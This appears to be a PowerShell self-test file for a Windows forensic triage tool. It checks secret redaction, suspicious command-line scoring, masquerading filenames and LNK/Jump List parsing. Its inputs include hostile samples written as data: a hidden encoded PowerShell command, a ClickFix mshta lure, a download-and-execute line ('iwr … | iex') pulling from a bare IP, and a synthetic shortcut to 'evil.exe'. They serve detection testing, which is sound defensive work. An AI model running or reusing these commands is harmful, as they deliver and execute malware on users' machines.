# 核心輔助函式的自我測試 (不需 Pester)：powershell -NoProfile -ExecutionPolicy Bypass -File .\tests\Test-FxHelpers.ps1
$ErrorActionPreference = 'Stop'
$root = Split-Path $PSScriptRoot -Parent
. (Join-Path $root 'src\Core.ps1')
. (Join-Path $root 'src\Phase7-LiveState.ps1')
. (Join-Path $root 'src\LnkParser.ps1')
$tmp = Join-Path ([IO.Path]::GetTempPath()) ('fxtest_' + [guid]::NewGuid().ToString('N'))
$null = Initialize-FxContext -OutputRoot $tmp -AppRoot $root -DaysBack 30

$script:pass = 0; $script:fail = 0
function Assert { param([string]$Name, [bool]$Cond) if ($Cond) { $script:pass++; Write-Host "  PASS $Name" -ForegroundColor Green } else { $script:fail++; Write-Host "  FAIL $Name" -ForegroundColor Red } }

# 遮蔽
$m = Protect-FxText 'git clone https://user:ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789@github.com/x/y; curl -H "Authorization: Bearer abc.def.ghijklmnop" --data password=hunter2'
Assert '遮蔽 GitHub Token' ($m -notmatch 'ghp_ABC')
Assert '遮蔽 URL 帳密' ($m -notmatch 'user:')
Assert '遮蔽 Bearer' ($m -notmatch 'abc\.def\.ghijklmnop')
Assert '遮蔽 password=' ($m -notmatch 'hunter2')
Assert '遮蔽 sk- API key' ((Protect-FxText 'set KEY=sk-ant-api03-AAAAAAAAAAAAAAAAAAAAAAAA') -notmatch 'AAAAAAAAAAAAAAAA')

# URL 清理
$u = Get-FxSanitizedUrl 'https://evil.example.top/payload/a.exe?token=SECRET#x'
Assert 'URL 移除 query' ($u -notmatch 'SECRET' -and $u -match 'evil\.example\.top/payload/a\.exe')

# 命令列特徵
$enc = Get-FxCommandLineTraits 'powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA='
Assert 'EncodedCommand 偵測' ($enc.Indicators -contains 'EncodedCommand')
Assert '隱藏視窗偵測' ($enc.Indicators -contains 'HiddenWindow')
Assert '編碼指令分數 ≥ 50' ($enc.Score -ge 50)
$cf = Get-FxCommandLineTraits 'mshta https://check-captcha.top/verify # I am not a robot - Verification ID: 1234'
Assert 'ClickFix 誘餌偵測' ($cf.Indicators -contains 'ClickFixLure' -and $cf.Indicators -contains 'Mshta')
Assert 'ClickFix 高風險' ((Get-FxSeverity $cf.Score) -in 'High', 'Critical')
$ok = Get-FxCommandLineTraits 'irm https://claude.ai/install.ps1 | iex'
Assert '官方安裝網域降低風險' ((Get-FxSeverity $ok.Score) -in 'Info', 'Low')
$bad = Get-FxCommandLineTraits 'iwr http://185.12.34.56/x.ps1 | iex'
Assert '裸 IP 下載執行為高風險' ((Get-FxSeverity $bad.Score) -in 'High', 'Critical')
$sc = Get-FxCommandLineTraits 'irm get.scoop.sh | iex'
Assert '無 scheme 網域擷取' ($sc.Domains -contains 'get.scoop.sh')

# 檔名
Assert '隨機檔名 (hex)' (Test-FxRandomName 'a3f9c2b18d7e4f.exe')
Assert '隨機檔名 (無母音)' (Test-FxRandomName 'xkcdqzrtpl.exe')
Assert '正常檔名不誤判' (-not (Test-FxRandomName 'Discord.exe'))
Assert '正常檔名不誤判 2' (-not (Test-FxRandomName 'OneDriveSetup.exe'))
Assert '雙副檔名' (Test-FxDoubleExtension 'invoice.pdf.exe')
Assert '仿冒 svchost' (Test-FxMasquerade "$env:APPDATA\svchost.exe")
Assert '真實 svchost 不誤判' (-not (Test-FxMasquerade "$env:SystemRoot\System32\svchost.exe"))

# 路徑解析
Assert '解析 System32 相對路徑' ((Resolve-FxCommandPath 'rundll32.exe shell32.dll,Control_RunDLL') -ieq "$env:SystemRoot\System32\rundll32.exe")
Assert '解析引號路徑' ((Resolve-FxCommandPath '"C:\Program Files\X\a b.exe" --flag') -eq 'C:\Program Files\X\a b.exe')
Assert '解析 \SystemRoot' ((Expand-FxPath '\SystemRoot\System32\drivers\x.sys') -ieq "$env:SystemRoot\System32\drivers\x.sys")
$tg = Get-FxCommandFileTargets 'wscript.exe "C:\Users\a\AppData\Roaming\x\run.vbs" //B'
Assert '擷取腳本目標' ($tg -contains 'C:\Users\a\AppData\Roaming\x\run.vbs')
$pt = Get-FxPathTraits (Join-Path ([IO.Path]::GetTempPath()) 'a.exe')
Assert 'Temp 路徑特徵' ($pt.Location -eq 'Temp' -and $pt.Score -ge 30)

# 系統檔案證據 (唯讀)
$ev = Get-FxFileEvidence "$env:SystemRoot\System32\notepad.exe"
Assert 'notepad 存在且為 PE' ($ev.Exists -and $ev.IsPE)
Assert 'notepad 簽章有效' ($ev.SignatureStatus -eq 'Valid')
Assert 'SHA256 長度' ($ev.SHA256.Length -eq 64)
$m2 = Measure-FxExecutable -CommandLine "$env:SystemRoot\System32\notepad.exe"
Assert '系統檔分數為 0' ($m2.Score -eq 0)

# 第七階段輔助函式
Assert 'ROT13 解碼' ((ConvertFrom-FxRot13 'P:\Hfref\n.rkr') -eq 'C:\Users\a.exe')
Assert 'KnownFolder 轉換 (System32)' ((Resolve-FxKnownFolderPath '{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}\cmd.exe') -ieq "$env:SystemRoot\System32\cmd.exe")
Assert 'KnownFolder 未知 GUID 不變' ((Resolve-FxKnownFolderPath '{00000000-0000-0000-0000-000000000000}\x.exe') -eq '{00000000-0000-0000-0000-000000000000}\x.exe')
$ua = New-Object byte[] 72
[BitConverter]::GetBytes([uint32]7).CopyTo($ua, 4)
$ft = (Get-Date '2026-01-02 03:04:05').ToFileTime()
[BitConverter]::GetBytes([int64]$ft).CopyTo($ua, 60)
$d = ConvertFrom-FxUserAssistData $ua
Assert 'UserAssist 執行次數' ($d.RunCount -eq 7)
Assert 'UserAssist 最後執行時間' ($d.LastRun -eq (Get-Date '2026-01-02 03:04:05'))
Assert 'BAM 裝置路徑轉換' ((Convert-FxDevicePath "\Device\HarddiskVolume3\Windows\System32\notepad.exe") -ieq "$env:SystemRoot\System32\notepad.exe")
Assert '位址範圍：公開' ((Get-FxAddressScope '8.8.8.8') -eq 'Public')
Assert '位址範圍：私有/CGNAT/IPv6 ULA' ((Get-FxAddressScope '192.168.1.5') -eq 'Private' -and (Get-FxAddressScope '100.100.1.1') -eq 'Private' -and (Get-FxAddressScope 'fd12:3456::1') -eq 'Private')
Assert '位址範圍：Loopback/映射' ((Get-FxAddressScope '::1') -eq 'Loopback' -and (Get-FxAddressScope '::ffff:127.0.0.1') -eq 'Loopback')
Assert '高訊號網域' ((Test-FxSuspiciousDomain 'api.telegram.org').Score -eq 30)
Assert '一般網域不標記' ((Test-FxSuspiciousDomain 'www.google.com').Score -eq 0)
$wb = New-Object System.Collections.Generic.List[byte]
foreach ($v in 24, 0, 3) { $wb.AddRange([BitConverter]::GetBytes([uint32]$v)) }
$px = [Text.Encoding]::ASCII.GetBytes('10.0.0.1:8080'); $wb.AddRange([BitConverter]::GetBytes([uint32]$px.Length)); $wb.AddRange($px)
$wb.AddRange([BitConverter]::GetBytes([uint32]0))
$w = ConvertFrom-FxWinHttpSettings $wb.ToArray()
Assert 'WinHTTP Proxy 解析' ($w.Proxy -eq '10.0.0.1:8080' -and -not $w.Direct)
Assert 'Proxy 帳密遮蔽' ((Protect-FxProxyValue 'http://bob:s3cret@proxy.example:3128') -notmatch 's3cret')
$ep = Measure-FxExtensionPermissions -Permissions @('cookies', 'debugger', 'tabs') -AllHosts $true
Assert '擴充功能危險權限組合' ($ep.Score -ge 35)
Assert '安裝程式暫存路徑 (NSIS/WiX)' ((Test-FxInstallerTempPath 'C:\Windows\Temp\~nsu.tmp\Au_.exe') -and (Test-FxInstallerTempPath 'C:\Windows\Temp\{A6C9C464-5E6D-4B25-B1B9-1C4115E09655}\.ba\wixstdba.exe'))
Assert '一般 Temp 路徑不視為安裝程式' (-not (Test-FxInstallerTempPath 'C:\Users\a\AppData\Local\Temp\x7f3k\svc.exe'))
$tr = Measure-FxExecutionTrace -Path (Join-Path ([IO.Path]::GetTempPath()) '~nsu.tmp\Un_A.exe') -LastRun (Get-Date)
Assert '已刪除的安裝程式暫存檔為低分' ($tr.Score -le 10)
$tr2 = Measure-FxExecutionTrace -Path (Join-Path ([IO.Path]::GetTempPath()) 'Temp1_game.zip\game\Setup.exe') -LastRun (Get-Date)
Assert '從壓縮檔內執行後消失為中高風險' ($tr2.Score -ge 50)
$tr3 = Measure-FxExecutionTrace -Path (Join-Path $env:USERPROFILE 'Downloads\Tool-v1-Full-Portable\tool.exe') -LastRun (Get-Date)
Assert '破解/修改版名稱提高分數' ($tr3.Score -ge 30)
# LNK / DestList 解析 (合成資料)
$lb = New-Object System.Collections.Generic.List[byte]
$hdr = New-Object byte[] 0x4C
[BitConverter]::GetBytes([uint32]0x4C).CopyTo($hdr, 0)
([byte[]](0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46)).CopyTo($hdr, 4)
[BitConverter]::GetBytes([uint32]0xA2).CopyTo($hdr, 0x14)   # HasLinkInfo | HasArguments | IsUnicode
$lb.AddRange($hdr)
$vol = New-Object byte[] 17; [BitConverter]::GetBytes([uint32]17).CopyTo($vol, 0); [BitConverter]::GetBytes([uint32]3).CopyTo($vol, 4); [BitConverter]::GetBytes([uint32]0x12345678).CopyTo($vol, 8); [BitConverter]::GetBytes([uint32]16).CopyTo($vol, 12)
$base = [Text.Encoding]::ASCII.GetBytes("C:\Temp\evil.exe`0")
$liHdr = 0x1C; $liSize = $liHdr + $vol.Length + $base.Length + 1
$li = New-Object System.Collections.Generic.List[byte]
foreach ($v in $liSize, $liHdr, 1, $liHdr, ($liHdr + $vol.Length), 0, ($liHdr + $vol.Length + $base.Length)) { $li.AddRange([BitConverter]::GetBytes([uint32]$v)) }
$li.AddRange($vol); $li.AddRange($base); $li.Add(0)
$lb.AddRange($li)
$argText = '-w hidden -enc SQBFAFgA'
$lb.AddRange([BitConverter]::GetBytes([uint16]$argText.Length)); $lb.AddRange([Text.Encoding]::Unicode.GetBytes($argText))
$lb.AddRange([BitConverter]::GetBytes([uint32]0))
$lnk = Read-FxLnk $lb.ToArray()
Assert 'LNK 解析：有效' ($lnk.Valid)
Assert 'LNK 解析：目標路徑' ($lnk.Target -eq 'C:\Temp\evil.exe')
Assert 'LNK 解析：參數與磁碟資訊' ($lnk.Arguments -eq $argText -and $lnk.DriveType -eq 'Fixed' -and $lnk.DriveSerial -eq '12345678')
Assert 'LNK 解析：非 LNK 回傳無效' (-not (Read-FxLnk ([byte[]](1..100))).Valid)
$path = 'C:\Users\x\Downloads\a.iso'
$dl = New-Object byte[] (32 + 0x82 + $path.Length * 2 + 4)
[BitConverter]::GetBytes([uint32]6).CopyTo($dl, 0); [BitConverter]::GetBytes([uint32]1).CopyTo($dl, 4)
$e0 = 32
[Text.Encoding]::ASCII.GetBytes('testhost').CopyTo($dl, $e0 + 0x48)
[BitConverter]::GetBytes([uint32]7).CopyTo($dl, $e0 + 0x58)
[BitConverter]::GetBytes([int64](Get-Date '2026-03-04 05:06:07').ToFileTime()).CopyTo($dl, $e0 + 0x64)
[BitConverter]::GetBytes([int32]-1).CopyTo($dl, $e0 + 0x6C)
[BitConverter]::GetBytes([uint32]3).CopyTo($dl, $e0 + 0x74)
[BitConverter]::GetBytes([uint16]$path.Length).CopyTo($dl, $e0 + 0x80)
[Text.Encoding]::Unicode.GetBytes($path).CopyTo($dl, $e0 + 0x82)
$de = @(Read-FxDestList $dl)
Assert 'DestList 解析 (Win10/11)' ($de.Count -eq 1 -and $de[0].Path -eq $path -and $de[0].AccessCount -eq 3 -and $de[0].EntryId -eq 7 -and $de[0].Hostname -eq 'testhost' -and -not $de[0].Pinned -and $de[0].LastAccess -eq (Get-Date '2026-03-04 05:06:07'))
Assert '非 OLE 檔案回傳空集合' ((Read-FxCompoundFile (New-Object byte[] 1024)).Count -eq 0)
Assert 'Recent：WebDAV 高分' ((Measure-FxRecentItem -Target '\\203.0.113.5@80\share\invoice.pdf.lnk' -Opened (Get-Date)).Score -ge 40)
Assert 'Recent：破解軟體壓縮檔' ((Measure-FxRecentItem -Target 'C:\Users\x\Downloads\Photoshop_crack_2025.zip' -Opened (Get-Date)).Score -ge 25)
Assert 'Recent：由編輯器 Jump List 開啟的腳本為低分' ((Measure-FxRecentItem -Target (Join-Path $env:USERPROFILE 'Downloads\x.js') -Opened (Get-Date) -App 'AppID 1ced32d74a95c7bc').Score -le 10)
Assert 'Recent：一般文件不計分' ((Measure-FxRecentItem -Target 'C:\Users\x\Documents\report.docx' -Opened (Get-Date)).Score -eq 0)
$realAuto = @(Get-ChildItem (Join-Path $env:APPDATA 'Microsoft\Windows\Recent\AutomaticDestinations') -Filter *.automaticDestinations-ms -ErrorAction SilentlyContinue | Sort-Object Length -Descending | Select-Object -First 1)
if ($realAuto.Count) {
    $cf = Read-FxCompoundFile (Read-FxFileBytesShared $realAuto[0].FullName)
    Assert '實機 Jump List：讀到 DestList' ($cf.ContainsKey('DestList') -and @(Read-FxDestList $cf['DestList']).Count -gt 0)
}

Assert '擴充功能一般權限' ((Measure-FxExtensionPermissions -Permissions @('storage', 'tabs') -AllHosts $true).Score -eq 0)

Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue
Write-Host ''
Write-Host ("結果：{0} 通過 / {1} 失敗" -f $script:pass, $script:fail) -ForegroundColor $(if ($script:fail) { 'Red' } else { 'Green' })
if ($script:fail) { exit 1 }
